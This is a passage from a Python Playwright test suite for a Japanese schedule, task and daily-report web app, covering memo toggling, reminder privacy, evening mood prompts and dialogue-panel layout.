                rows.nth(1).locator(".memo-toggle").press("Enter")  # キーボードでも開く。「次 ・ あと◯」の行も名前が残る
                self.assertEqual(state(1)[1], True)
                self.assertGreaterEqual(rows.nth(1).locator(".schedule-title").bounding_box()["width"], 80)
                over = rows.nth(1).evaluate("(e) => e.getBoundingClientRect().bottom - document.querySelector('.tabbar').getBoundingClientRect().top")
                self.assertLessEqual(over, 0)  # 下のタブに隠れない
                self.assertEqual(page.evaluate("document.documentElement.scrollWidth - innerWidth"), 0)
                small = page.eval_on_selector_all(box + " .memo-toggle, " + box + " .memo-full button", "els => els.filter((e) => { const r = e.getBoundingClientRect(); return r.height && r.height < 44; }).length")
                self.assertEqual(small, 0)
                rows.nth(0).locator(".memo-full p").click()  # 読んでいる所を押しても閉じない
                self.assertEqual(state(0)[1], True)
                page.evaluate("Schedule.refresh()")  # 描き直しても開いたまま
                self.assertEqual(state(0)[1], True)
                rows.nth(0).locator(".schedule-title").click()
                self.assertEqual(state(0), [True, False, "開く ▾", "false"])
                edit = rows.nth(1).locator(".memo-full button")
                self.assertEqual(edit.text_content(), "編集 ›")
                right = rows.nth(1).evaluate("(e) => ['.memo-edit', '.memo-toggle'].map((s) => Math.round(e.querySelector(s).getBoundingClientRect().right))")
                self.assertEqual(right[0], right[1])  # 押す所は右端にそろえる
                sizes = rows.nth(1).evaluate("(e) => ['.memo-edit', '.memo-full p'].map((s) => getComputedStyle(e.querySelector(s)).fontSize)")
                self.assertEqual(sizes[0], sizes[1])  # メモの文字より大きくしない
                edit.click()
                self.assertEqual([page.text_content("#event-form-title"), page.input_value("#event-title"), page.input_value("#event-memo")], ["予定を編集", "打ち合わせ", long])
                page.click("#event-cancel")
                page.wait_for_selector("#event-sheet", state="hidden", timeout=3_000)
                rows.nth(2).click()  # 入りきるメモの行
                self.assertEqual(page.input_value("#event-title"), "歯医者")
        # ホームから開いたときも（画面に出てから測る）
        page = self.clock_page(10, 0, day=9, init_script="localStorage.setItem('schedule.view', 'month'); localStorage.setItem('db.events', %s);" % json.dumps(json.dumps(events)))
        page.click("nav.tabbar a[href='#schedule']")
        page.wait_for_selector("#cal-day-list .memo-toggle", timeout=3_000)

    def test_long_memo_sounds(self):
        page = self.schedule_page(mode="month", events=[{**_ev(1, "2026-11-09", "さきおねー"), "memo": "一\n二\n三\n四"}])
        self.press_sounds(page, [("#cal-day-list .schedule-title", ["open"]), ("#cal-day-list .memo-full p", []), ("#cal-day-list .memo-toggle", ["close"]),
                                 ("#cal-day-list .memo-toggle", ["open"]), ("#cal-day-list .memo-full button", ["open"])])

    def test_event_save_failure_keeps_form(self):
        """保存できなかったら（容量がいっぱいなど）、知らせて入力を残す"""
        page = self.schedule_page(hour=10)
        page.evaluate("""() => { const orig = Storage.prototype.setItem;
          Storage.prototype.setItem = function (k, v) { if (k === 'db.events') throw new Error('QuotaExceededError'); return orig.call(this, k, v); }; }""")
        page.click("#event-add-open")
        page.fill("#event-title", "買い出し")
        page.click("#event-save")
        self.assertEqual(page.text_content("#event-form-status"), "保存できませんでした。もう一度試してください")
        self.assertTrue(page.is_visible("#event-form"))  # 入力は残す
        self.assertEqual(page.input_value("#event-title"), "買い出し")
        self.assertEqual(self.stored_events(page), [])

    def test_event_reminders_and_wake_line(self):
        """予定の10分前に声を掛ける（D-167）。終日の予定・もう過ぎた時刻には掛けない。メモは送らない。起きたときに今日の予定を添える"""
        events = [{"id": "a", "title": "歯医者", "allDay": False, "date": "2026-11-09", "start": "17:30", "end": "18:00", "memo": "保険証を持つ"},
                  {"id": "b", "title": "出張", "allDay": True, "date": "2026-11-09", "endDate": "2026-11-09"},
                  {"id": "c", "title": "朝会", "allDay": False, "date": "2026-11-09", "start": "07:30", "end": "08:00"}]
        page, posts = self.sync_page(hour=7, minute=25, voice=True, configured=False, local_events=events)
        for _ in range(40):
            page.clock.run_for(500)
            page.wait_for_timeout(50)
            if any(p == "schedule" and b["key"].startswith("event:") for p, b in self.voice_calls):
                break
        page.clock.run_for(1500)
        page.wait_for_timeout(200)
        sched = {b["key"]: b for p, b in self.voice_calls if p == "schedule" and b["key"].startswith("event:")}
        self.assertEqual(len(sched), 1)  # 終日の予定と、10分前（07:20）を過ぎた朝会には掛けない
        ev = list(sched.values())[0]
        self.assertTrue(ev["key"].startswith("event:2026-11-09:"))
        self.assertEqual(ev["at"], self.ms(9, 17, 20))
        # 送信サーバーには予定の名前もメモも送らない。キーにも名前は入れない（予定の id だけから作る。D-171 ④）
        self.assert_wire_only(ev)
        self.assertNotIn("歯医者", json.dumps(ev, ensure_ascii=False))
        self.assertNotIn("%E6%AD%AF", json.dumps(ev))
        self.assertNotIn("保険証", json.dumps(ev, ensure_ascii=False))
        self.assertEqual(ev["key"], "event:2026-11-09:" + page.evaluate("(() => { let h = 0; for (const c of 'a') h = (h * 31 + c.charCodeAt(0)) >>> 0; return h.toString(36); })()"))
        local = self.notice(page, ev["key"])  # 名前入りの文と開く先は端末の控えにだけある
        self.assertIn("歯医者", local["body"])  # 文はテスト用のセリフ集（固定）から
        self.assertNotIn("保険証", json.dumps(local, ensure_ascii=False))
        self.assertIn("trigger=event_before.default", local["url"])
        self.assertIn("title=%E6%AD%AF%E5%8C%BB%E8%80%85", local["url"])
        # 予定を消すと、その声掛けを取り消す
        page.evaluate("Calendar.remove('a')")
        page.clock.run_for(3000)
        page.wait_for_timeout(200)
        self.assertIn(ev["key"], [b.get("key") for p, b in self.voice_calls if p == "cancel"] + [k for p, b in self.voice_calls if p == "cancel" for k in (b.get("keys") or [])])
        page.evaluate("Calendar.restore({ events: %s, series: null })" % json.dumps(json.dumps(events)))
        # 起きたときに今日の予定を添える
        page.click(".act[data-record=wake]")
        self.assertTrue(page.text_content("#bubble-text").endswith("今日は予定が3件ある。最初は07:30の「朝会」だ。"))
        # 通知から開くと予定の名前入りのセリフ
        page.goto(self.base + "index.html?mode=standalone&source=webpush&trigger=event_before.default&line=0&title=" + "%E6%AD%AF%E5%8C%BB%E8%80%85")
        page.wait_for_function("dialogue !== null")
        self.assertIn("「歯医者」", page.text_content("#bubble-text"))
        self.assertNotIn("title=", page.url)

    def test_event_before_lines_say_ten_minutes(self):
        """本物のセリフ集：予定の前の通知は「10分」（D-167。仮案：利用者の確認待ち）"""
        data = json.loads((APP_DIR / "data" / "dialogue.json").read_text(encoding="utf-8"))
        cond = data["event_before"]["conditions"][0]
        lines = cond["lines"] + cond["lines_friend"] + cond["lines_sweet"]
        self.assertTrue(any("10分" in x for x in lines))
        self.assertFalse(any("30分" in x for x in lines))

    def test_sync_sends_events(self):
        """スプレッドシートに予定を控える（D-165 ④）。くり返しの曜日とメモも送る"""
        page, posts = self.sync_page()
        page.evaluate("""() => { Calendar.add({ title: '英会話', memo: '教材', allDay: false, date: '2026-11-11', start: '23:30', end: '00:30', repeat: [3] });
          Calendar.add({ title: '旅行', allDay: true, date: '2026-11-20', endDate: '2026-11-22' }); }""")
        page.clock.run_for(6000)
        page.wait_for_function("JSON.parse(localStorage.getItem('db.sync')).lastAt > 0", timeout=3_000)
        body = posts[-1][1]
        rows = [(e["title"], e["allDay"], e["date"], e["start"], e["endDate"], e["end"], e["memo"], e["repeat"]) for e in body["events"]]
        self.assertEqual(rows[0], ("英会話", "", "2026-11-11", "23:30", "2026-11-12", "00:30", "教材", "毎週 水"))  # 次の日にまたぐ
        self.assertIn(("旅行", "終日", "2026-11-20", "", "2026-11-22", "", "", ""), rows)
        self.assertTrue(all(e["id"] and e["createdAt"] for e in body["events"]))

    # ---------- 完了したタスクを日報へ・仕事終わりの提案・操作への反応・一言の面の紋章（D-059） ----------
    def test_task_to_report_on_complete_and_undo(self):
        page = self.tasks_page(hour=10)
        page.click(ADD_NONE)
        self.assertEqual(page.get_attribute("#task-report", "aria-checked"), "true")  # 作るたびにオンから（D-091）
        page.fill("#task-title", "見積もりを送る")
        page.click("#task-submit")
        self.assertNotIn("完了したら日報へ", page.text_content("#task-list"))  # 表記はしない（D-120）
        self.assertTrue(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["toReport"])
        page.click("#task-list .task-done-btn")
        page.wait_for_selector("#done-list li", state="attached", timeout=3_000)
        self.assertIn("日報に入れました", page.text_content("#task-toast"))
        r = json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]
        self.assertEqual(r["tasks"], ["見積もりを送る"])  # 本人が書いた文とは分けて持つ（D-149）
        self.assertTrue(r["savedAt"])
        page.click("#task-toast .undo")  # 取り消すと日報からも外す（ほかに何もなければ日報ごと消える）
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.reports')")), {})
        # 日報に書いてある日：書いた文はそのまま、完了したタスクは入力欄の下に出る
        page.evaluate("location.hash = '#report'")
        page.fill("#report-log", "会議")
        page.click("#report-save")
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list .task-done-btn")
        page.wait_for_selector("#done-list li", state="attached", timeout=3_000)
        r = json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]
        self.assertEqual((r["log"], r["tasks"]), ("会議", ["見積もりを送る"]))
        page.evaluate("location.hash = '#report'")
        self.assertEqual(page.input_value("#report-log"), "会議")
        self.assertEqual(page.text_content("#report-tasks"), "完了したタスク：見積もりを送る")
        page.evaluate("location.hash = '#tasks'")
        page.click("#done-section summary")
        page.click("#done-list .task-done-btn")  # 未完了に戻すと外す
        r = json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]
        self.assertEqual((r["log"], r["tasks"]), ("会議", []))
        page.evaluate("location.hash = '#report'")
        self.assertTrue(page.is_hidden("#report-tasks"))

    def test_task_without_report_switch_does_not_touch_report(self):
        tasks = [{"id": "a", "title": "洗濯", "due": None, "done": False, "createdAt": 1}]
        page = self.tasks_page(tasks=tasks)
        page.click("#task-list .task-done-btn")
        page.wait_for_selector("#done-list li", state="attached", timeout=3_000)
        self.assertIsNone(page.evaluate("localStorage.getItem('db.reports')"))
        # 完了の反応（D-059）
        self.assertIn(page.text_content("#tasks-say-line"), ["今は抱えているものはないな。", "やることが出てきたら、ここに書いておけ。"])  # 0件になったら空の一言
        tasks = [{"id": "a", "title": "洗濯", "due": None, "done": False, "createdAt": 1}, {"id": "b", "title": "掃除", "due": None, "done": False, "createdAt": 2}]
        page = self.tasks_page(tasks=tasks)
        page.click("#task-list li[data-id=a] .task-done-btn")
        page.wait_for_selector("#done-list li", state="attached", timeout=3_000)
        self.assertIn(page.text_content("#tasks-say-line"), ["片づいたな。次に移れ。", "一つ減ったな。"])

    def test_work_end_offers_to_postpone_due_tasks(self):
        tasks = [{"id": "a", "title": "見積もり", "due": "2026-11-09", "done": False, "createdAt": 1},
                 {"id": "b", "title": "請求書", "due": "2026-11-05", "done": False, "createdAt": 2},
                 {"id": "c", "title": "読書", "due": None, "done": False, "createdAt": 3}]
        init = "localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)) + MOOD_NORMAL  # 調子は聞いたあと（D-073）
        page = self.clock_page(18, 20, init_script=init)  # 仕事終わりの時刻（18:30）の前
        self.assertTrue(page.is_hidden("#bubble-choices"))
        page.click(".act[data-record=work_end]")
        self.assertEqual(page.text_content("#bubble-text"), "今日までのものが2件残っている。明日に回すかどうかは、自分で決めろ。")
        self.assertTrue(page.is_visible("#bubble-choices"))
        self.assertEqual(self.primaries(page), ["dinner"])  # 金の塗りは記録の1つだけ（選択肢は塗らない）
        self.assertLessEqual(page.evaluate("document.documentElement.scrollHeight"), page.evaluate("innerHeight"))  # ホームはスクロールしない
        page.click("#choice-postpone")
        self.assertEqual(page.text_content("#bubble-text"), "明日に回した。今日はここまでだ。")
        self.assertTrue(page.is_hidden("#bubble-choices"))
        due = {t["id"]: t["due"] for t in json.loads(page.evaluate("localStorage.getItem('db.tasks')"))}
        self.assertEqual(due, {"a": "2026-11-10", "b": "2026-11-10", "c": None})
        # 「このまま」・残りがない日は聞かない
        page = self.clock_page(18, 20, init_script=init)
        page.click(".act[data-record=work_end]")
        page.click("#choice-keep")
        self.assertEqual(page.text_content("#bubble-text"), "わかった。無理のない分だけでいい。")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["due"], "2026-11-09")
        page = self.clock_page(18, 20, init_script=MOOD_NORMAL)
        page.click(".act[data-record=work_end]")
        self.assertTrue(page.is_hidden("#bubble-choices"))
        self.assertEqual(page.text_content("#bubble-text"), "今日の仕事はここまでだ。切り替えろ。")

    def test_work_end_asks_mood_then_offers(self):
        """仕事終わりで今日の調子を聞き、日報の調子に入れる。疲れたなら回すほうを先に言う（D-073）"""
        tasks = [{"id": "a", "title": "見積もり", "due": "2026-11-09", "done": False, "createdAt": 1}]
        init = "localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks))
        page = self.clock_page(18, 20, init_script=init)
        page.click(".act[data-record=work_end]")
        self.assertEqual(page.text_content("#bubble-text"), "今日の調子はどうだった。")
        self.assertEqual(page.eval_on_selector_all("#bubble-mood .chip", "els => els.map(e => e.textContent)"), ["元気", "ふつう", "疲れた"])
        self.assertTrue(page.is_hidden("#bubble-choices"))
        self.assertTrue(page.evaluate("document.querySelector('#view-home .dialogue').contains(document.getElementById('toast'))"))  # 取り消しはセリフの面の中
        self.assertLessEqual(page.evaluate("document.documentElement.scrollHeight"), page.evaluate("innerHeight"))
        page.click("#bubble-mood [data-mood=tired]")
        self.assertEqual(page.text_content("#bubble-text"), "疲れているなら、今日までの1件は明日に回してもいい。決めるのは自分だ。")
        self.assertTrue(page.is_visible("#bubble-choices"))
        self.assertTrue(page.is_hidden("#bubble-mood"))
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]["mood"], "tired")
        page.evaluate("location.hash = '#report'")  # 日報で直せる
        self.assertEqual(page.get_attribute("#report-form .mood[data-mood=tired]", "aria-pressed"), "true")
        # 調子がわかっている日は聞かない。残りがなければ調子への一言
        page = self.clock_page(18, 20, init_script=MOOD_NORMAL)
        page.click(".act[data-record=work_end]")
        self.assertTrue(page.is_hidden("#bubble-mood"))
        page = self.clock_page(18, 20)
        page.click(".act[data-record=work_end]")
        page.click("#bubble-mood [data-mood=good]")
        self.assertEqual(page.text_content("#bubble-text"), "わかった。今日はここまでだ。")
        page = self.clock_page(18, 20)
        page.click(".act[data-record=work_end]")
        page.click("#bubble-mood [data-mood=tired]")
        self.assertEqual(page.text_content("#bubble-text"), "そうか。今日は早めに休め。")

    def test_night_record_asks_mood_when_not_asked_yet(self):
        """仕事終わりで調子を聞かなかった日は、夕食・入浴・就寝のうち最初の記録で、返事の代わりに1日1回だけ聞く（D-275）"""
        ask = "今日の調子はどうだった。"
        asked = lambda p: (p.text_content("#bubble-text") == ask, p.is_visible("#bubble-mood"))
        mood = lambda p, day: (json.loads(p.evaluate("localStorage.getItem('db.reports')") or "{}").get(day) or {}).get("mood")
        press = lambda p, kind: (p.evaluate("(k) => { Records.unset(k); pressRecord(k); }", kind), p.clock.run_for(200))
        tasks = "localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps([{"id": "a", "title": "見積もり", "due": "2026-11-14", "done": False, "createdAt": 1}]))
        # 休みの日（土曜）：夕食で聞く。答えは日報の調子に入る。タスクを回すかまでは聞かない。次の入浴では聞かない
        page = self.clock_page(19, 10, day=14, init_script=tasks)
        self.assertIsNone(page.query_selector(".act[data-record=work_end]"))
        page.click(".act[data-record=dinner]")
        self.assertEqual(asked(page), (True, True))
        self.assertLessEqual(page.evaluate("document.documentElement.scrollHeight"), page.evaluate("innerHeight"))
        page.click("#bubble-mood [data-mood=tired]")
        self.assertEqual((page.text_content("#bubble-text"), page.is_visible("#bubble-mood"), page.is_visible("#bubble-choices")), ("そうか。今日は早めに休め。", False, False))
        self.assertEqual(mood(page, "2026-11-14"), "tired")
        press(page, "bath")
        self.assertEqual(asked(page), (False, False))
        # 答えなかったときも、その日はもう聞かない。聞いた記録を取り消したら、答えのボタンも消えて、次の記録でもう一度聞く
        page = self.clock_page(19, 10, day=14)
        before = page.text_content("#bubble-text")
        page.click(".act[data-record=dinner]")
        page.click("#toast button")
        self.assertEqual((page.text_content("#bubble-text"), page.is_visible("#bubble-mood")), (before, False))
        press(page, "bath")
        self.assertEqual(asked(page), (True, True))
        press(page, "sleep")
        self.assertEqual(asked(page), (False, False))
        self.assertIsNone(mood(page, "2026-11-14"))
        # 仕事の日：終わりの時刻（18:30）の前の夕食では聞かない。過ぎていれば聞く（押し忘れ）
        for minute, want in ((20, (False, False)), (40, (True, True))):
            page = self.clock_page(18, minute)
            page.click(".act[data-record=dinner]")
            self.assertEqual(asked(page), want, minute)
        # 仕事終わりで聞かれて、答えずに開き直した日も、夜の記録で聞く。答えていれば聞かない
        for answer in (False, True):
            page = self.clock_page(18, 40)
            page.click(".act[data-record=work_end]")
            if answer:
                page.click("#bubble-mood [data-mood=good]")
            page.reload()
            page.wait_for_function("dialogue !== null")
            press(page, "bath")
            self.assertEqual(asked(page), (not answer, not answer))
        # 日中の過ごし方が「なし」でも聞く。昼間の記録・日報で調子を選んだ日・つらい言葉について聞いた日（D-260）は聞かない
        none = "localStorage.setItem('db.prefs', JSON.stringify({ daytime: 'none' }));"
        heavy = "localStorage.setItem('db.reports', JSON.stringify({ '2026-11-14': { mood: null, log: 'x', savedAt: 1, heavy: { at: 1 } } }));"
        for hour, day, init, want in ((19, 9, none, True), (15, 14, "", False), (19, 9, MOOD_NORMAL, False), (19, 14, heavy, False)):
            page = self.clock_page(hour, 10, day=day, init_script=init or None)
            press(page, "dinner")
            self.assertEqual(asked(page), (want, want), (hour, day, init))

    def test_mood_reply_does_not_suggest_what_is_done(self):
        """調子を答えたあとの一言で、もう済ませた入浴を勧めない（D-275）"""
        page = self.clock_page(22, 40, day=14)
        got = page.evaluate("""() => { const c = dialogue.work_end_mood.conditions.find((x) => x.id === 'ok'), keep = c.lines, out = {};
          c.lines = ['ならいい。', '風呂でも入って寝ろ。', '今夜は好きに過ごせ。'];
          for (const kinds of [['dinner'], ['dinner', 'bath'], ['dinner', 'bath', 'sleep']]) { const seen = new Set();
            for (let i = 0; i < 40; i++) { localStorage.removeItem('db.records'); localStorage.removeItem('db.reports'); localStorage.removeItem('db.evening');
              for (const k of kinds) Records.set(k); document.querySelector('#bubble-mood [data-mood=good]').click(); seen.add(document.getElementById('bubble-text').textContent); }
            out[kinds.length] = [...seen].sort(); }
          c.lines = keep; return out; }""")
        self.assertEqual(got, {"1": ["ならいい。", "今夜は好きに過ごせ。", "風呂でも入って寝ろ。"], "2": ["ならいい。", "今夜は好きに過ごせ。"], "3": ["ならいい。"]})

    def test_evening_offer_on_home_once_a_day(self):
        """仕事終わりの時刻を過ぎてホームを開くと、今日までの残りがあれば提案を1回だけ出す。通知はしない（D-073）"""
        tasks = [{"id": "a", "title": "見積もり", "due": "2026-11-09", "done": False, "createdAt": 1}]
        init = "localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks))
        page = self.clock_page(18, 20, init_script=init)
        self.assertTrue(page.is_hidden("#bubble-choices"))  # 時刻の前は出さない
        page = self.clock_page(18, 40, init_script=init)
        self.assertEqual(page.text_content("#bubble-text"), "仕事の時間は過ぎたな。今日までのものが1件残っている。明日に回すか、自分で決めろ。")
        self.assertTrue(page.is_visible("#bubble-choices"))
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.evening')")), {"date": "2026-11-09"})
        page.reload()  # その日はもう出さない
        page.wait_for_function("dialogue !== null")
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        self.assertTrue(page.is_hidden("#bubble-choices"))
        # 疲れている日は回すほうを先に。休日（仕事終わりの時刻なし）は出さない
        tired = init + "localStorage.setItem('db.reports', JSON.stringify({ '2026-11-09': { mood: 'tired', done: '', left: '', tomorrow: '', savedAt: 1 } }));"
        page = self.clock_page(18, 40, init_script=tired)
        self.assertIn("疲れているなら", page.text_content("#bubble-text"))
        page = self.clock_page(18, 40, day=8, init_script=init)  # 11/8 は日曜
        self.assertTrue(page.is_hidden("#bubble-choices"))

    PLAIN_SAYS = ("#schedule-say", "#tasks-say", "#timer-say", "#timer-done .dialogue-mini", "#report-say", "#report-reply", "#setup-say")
    FACE_SAYS = ("#weekly", "#routine-review", "#view-summary .summary-say")

    def test_face_only_on_weekly_summary(self):
        """キィニチの顔は、週次サマリーの一言だけ。ふだん使う画面の一言と初期設定の質問には出さず、場所も空けない（D-227）"""
        page = self.clock_page(10, 0)
        look = lambda sel: page.evaluate("""(sel) => {
          const e = document.querySelector(sel);
          for (let n = e; n && n !== document.body; n = n.parentElement) { n.hidden = false; n.style.display = getComputedStyle(n).display === 'none' ? 'block' : ''; }
          e.classList.add('dialogue-mini'); e.style.display = '';
          const c = getComputedStyle(e), b = getComputedStyle(e, '::before');
          return { face: b.content !== 'none' && b.backgroundImage.includes('mini-face.png'), cols: c.gridTemplateColumns.split(' ').length };
        }""", sel)
        for sel in self.PLAIN_SAYS:
            with self.subTest(sel=sel):
                self.assertEqual(look(sel), {"face": False, "cols": 1})
        for sel in self.FACE_SAYS:
            with self.subTest(sel=sel):
                self.assertEqual(look(sel), {"face": True, "cols": 2})
        # ここに書いていない一言の面が増えたら、顔を出すかどうかを決めてから足す
        self.assertEqual(page.eval_on_selector_all(".dialogue-mini", "els => els.length"), len(self.PLAIN_SAYS) + len(self.FACE_SAYS))

    def test_daily_says_start_at_the_left_edge(self):
        """ふだん使う画面の一言（D-227）：名前もセリフも面の左端から始まり、左右の余白が同じ。1〜3行のどれでも上下の余白がそろい、横にはみ出さない。
        面の高さは、同じ行数ならどの画面でも同じ（タイマーだけ厚くしない。D-271）"""
        for size in ((360, 740), (375, 667), (393, 852)):
            page = self.clock_page(10, 0, size=size)
            panels = {}
            for view in ("schedule", "tasks", "timer", "report"):
                page.evaluate("(v) => { location.hash = '#' + v; }", view)
                page.wait_for_selector(f"#{view}-say")
                heights = {}
                for text in ("今日の分はまだだ。", "今日が期限のものから、先に手をつけてくれ。", "今日が期限のものから、先に手をつけてくれ。残りは明日に回していい。急がなくていい。"):
                    m = page.evaluate("""([v, text]) => {
                      const e = document.getElementById(v + '-say'), l = e.querySelector('.line');
                      l.textContent = text;
                      const R = e.getBoundingClientRect(), L = l.getBoundingClientRect(), N = e.querySelector('.nameplate').getBoundingClientRect();
                      return { left: L.left - R.left, right: R.right - L.right, name: N.left - R.left,
                        rows: Math.round(L.height / parseFloat(getComputedStyle(l).lineHeight)), top: N.top - R.top, bottom: R.bottom - L.bottom, panel: R.height, wide: document.documentElement.scrollWidth - innerWidth };
                    }""", [view, text])
                    with self.subTest(size=size, view=view, rows=m["rows"]):
                        self.assertEqual([round(m["left"], 2), round(m["right"], 2), round(m["name"], 2), m["wide"]], [16, 16, 16, 0])
                        self.assertAlmostEqual(m["top"], m["bottom"], delta=0.6)  # 文の下だけ空かない
                    heights[m["rows"]] = m["panel"]
                self.assertTrue({1, 2} <= set(heights), heights)
                for rows, panel in heights.items():
                    self.assertAlmostEqual(panel, panels.setdefault(rows, panel), delta=0.6, msg=(size, view, rows))

    def test_weekly_says_keep_face_beside_the_name(self):
        """週次サマリーの一言（D-226・D-227）：顔は名前の横に、絵の縦横の比のまま幅 60px で出る"""
        for size in ((375, 667), (393, 852)):
            page = self.clock_page(10, 0, "#summary", size=size)
            page.wait_for_selector("#view-summary .summary-say")
            m = page.evaluate("""async () => {
              const e = document.querySelector('#view-summary .summary-say'), b = getComputedStyle(e, '::before'), img = new Image();
              img.src = b.backgroundImage.slice(5, -2); await img.decode();
              const R = e.getBoundingClientRect(), L = document.getElementById('summary-problems').getBoundingClientRect(), N = e.querySelector('.nameplate').getBoundingClientRect();
              return { file: img.src.split('/').pop(), natural: img.naturalWidth / img.naturalHeight, w: parseFloat(b.width), h: parseFloat(b.height), align: b.alignSelf, line: L.left - R.left, name: N.left - R.left, wide: document.documentElement.scrollWidth - innerWidth };
            }""")
            with self.subTest(size=size):
                self.assertEqual([m["file"], m["w"], m["align"], round(m["line"], 2), round(m["name"], 2), m["wide"]], ["mini-face.png", 60, "start", 84, 84, 0])
                self.assertAlmostEqual(m["w"] / m["h"], m["natural"], delta=0.01)  # 絵を縦横にゆがめない

    # ---------- R5 の利用者の決定（D-060 ⑫⑬⑮） ----------
    def test_undo_toast_moves_into_dialogue_during_proposal(self):
        tasks = [{"id": "a", "title": "見積もり", "due": "2026-11-09", "done": False, "createdAt": 1}]
        page = self.clock_page(18, 20, init_script="localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)) + MOOD_NORMAL)
        page.click(".act[data-record=work_end]")
        self.assertTrue(page.is_visible("#bubble-choices"))
        self.assertTrue(page.is_visible("#toast"))
        self.assertTrue(page.evaluate("document.querySelector('#view-home .dialogue').contains(document.getElementById('toast'))"))
        overlap = page.evaluate("""() => { const t = document.getElementById('toast').getBoundingClientRect(); const n = document.querySelector('.next-strip').getBoundingClientRect();
          return t.bottom > n.top && t.top < n.bottom; }""")
        self.assertFalse(overlap)  # NEXT を隠さない
        page.click("#toast .undo")  # 取り消しは効く
        self.assertNotIn("done", page.get_attribute(".act[data-record=work_end]", "class") or "")
        page.click(".act[data-record=work_end]")
        page.click("#choice-keep")  # 選んだら、取り消しの表示はふだんの場所に戻る
        self.assertFalse(page.evaluate("document.querySelector('#view-home .dialogue').contains(document.getElementById('toast'))"))
        page.click(".act[data-record=dinner]")
        self.assertTrue(page.is_visible("#toast"))
        self.assertFalse(page.evaluate("document.getElementById('toast').classList.contains('in-dialogue')"))

    def test_undo_toast_in_dialogue_is_not_cut_off(self):
        """夕方の提案中、セリフの面の中の取り消しの表示は文を途中で切らない（13px、入らなければ折り返す）。ホームははみ出さない（D-064 ⑧、I3-02）"""
        tasks = [{"id": "a", "title": "見積もり", "due": "2026-11-09", "done": False, "createdAt": 1}]
        for size, safe in (((393, 852), (59, 34)), ((375, 667), (20, 0))):
            page = self.clock_page(18, 20, size=size, safe=safe, init_script="localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)) + MOOD_NORMAL)
            page.click(".act[data-record=work_end]")
            self.assertTrue(page.evaluate("document.getElementById('toast').classList.contains('in-dialogue')"))
            span = page.eval_on_selector("#toast > span", "e => [e.textContent, e.scrollWidth <= e.clientWidth, getComputedStyle(e).fontSize]")
            self.assertIn("仕事終わり", span[0])
            self.assertTrue(span[1], size)          # 「…」で切れていない
            self.assertEqual(span[2], "13px", size)
            self.assertGreaterEqual(page.eval_on_selector("#toast .undo", "e => e.getBoundingClientRect().height"), 44)
            self.assertLessEqual(page.evaluate("document.documentElement.scrollHeight"), page.evaluate("innerHeight"), size)  # V4-02

    def test_settings_texts_are_short_with_details_and_caution(self):
        page = self.clock_page(10, 0, "#set-kiinichi")
        def each(sel, js):  # 分けた画面（D-266）を順に開いて集める
            out = []
            for view in self.SET_VIEWS:
                page.evaluate("v => { location.hash = '#' + v; }", view)
                page.wait_for_selector(f"#view-{view}", state="visible")
                out += page.eval_on_selector_all(f"#view-{view} {sel}", js)
            return out
        notes = each(".card > p.note", "els => els.map(e => [e.textContent, Math.round(e.getBoundingClientRect().height / parseFloat(getComputedStyle(e).lineHeight || 20))])")
        texts = [t for t, _ in notes]
        self.assertIn("日報をもとに、キィニチが1週間を振り返ります。週に1回作成し、週次サマリーに出します。", texts)  # D-201
        self.assertIn("アプリを閉じていても声をかけます。先に記録するか「今日はなし」にすると、その声掛けは取り消します。", texts)
        self.assertIn("オフにすると、タスク・タイマー・予定・日報の一言を出しません。", texts)
        self.assertGreaterEqual(len(each(".card .more", "els => els.map(() => 1)")), 7)
        self.assertTrue(page.is_hidden("#view-set-weekly .more .note >> nth=0"))  # 「詳しく」は閉じている
        page.click("#view-set-weekly .more summary >> nth=0")
        self.assertTrue(page.is_visible("#view-set-weekly .more .note >> nth=0"))
        line = page.eval_on_selector("#view-set-weekly .card > p.note", "e => parseFloat(getComputedStyle(e).fontSize) * 1.5")
        page.set_viewport_size({"width": 393, "height": 852})
        rows = dict(each(".card > p.note", "els => els.map(e => [e.textContent, e.getBoundingClientRect().height])"))
        for text in (page.text_content("#tone-note"), "アプリを閉じていても声をかけます。先に記録するか「今日はなし」にすると、その声掛けは取り消します。"):
            self.assertLessEqual(rows.pop(text), line * 3 + 2)  # この2つは3行まで（利用者の決めた文。D-241）
        self.assertEqual([t for t, h in rows.items() if h > line * 2 + 2], [])  # 2行以内
        page.evaluate("location.hash = '#system'")
        text = page.text_content("#view-system")
        self.assertIn("アプリを削除すると、記録も消えます。元に戻すには、「引っ越し」で書き出したファイルが必要です", text)
        self.assertIn("機種変更のときに使います", text)  # 引っ越し（D-200 ⑤）
        self.assertIn("ほかの人から受け取ったファイルは読み込まないでください", text)

    def test_explanations_follow_writing_rules(self):
        """説明文の決まり（D-201・CR-G12）：1つの段落・項目は100字くらいまで。保存先と送信の有無を書く。同じものは同じ言葉で呼ぶ。
        週報で送信するものの文は、設定・同意・データの取り扱いの3か所で同じ"""
        page = self.clock_page(10, 0, "#settings")
        texts = page.eval_on_selector_all("[id^=view-set-] .more .note:not(ul), [id^=view-set-] .more li, #view-summary .more .note:not(ul), #weekly-consent p, #weekly-consent li, #view-system .more li, #view-system [data-privacy] p",
                                          "els => els.map(e => { const c = e.cloneNode(true); for (const u of c.querySelectorAll('ul')) u.remove(); return c.textContent.trim(); })")
        self.assertGreater(len(texts), 25)
        self.assertEqual([t for t in texts if len(t) > 110], [])
        card = lambda sel: page.evaluate("s => document.querySelector(s).closest('section.card').textContent", sel)
        for sel in ("#tone-note", "#sound-volume", "#pref-follow", "#ring-colors", "#pref-weekly", "#pref-voice", "#portrait-state"):  # 保存先
            self.assertIn("端末内に保存し", card(sel), sel)
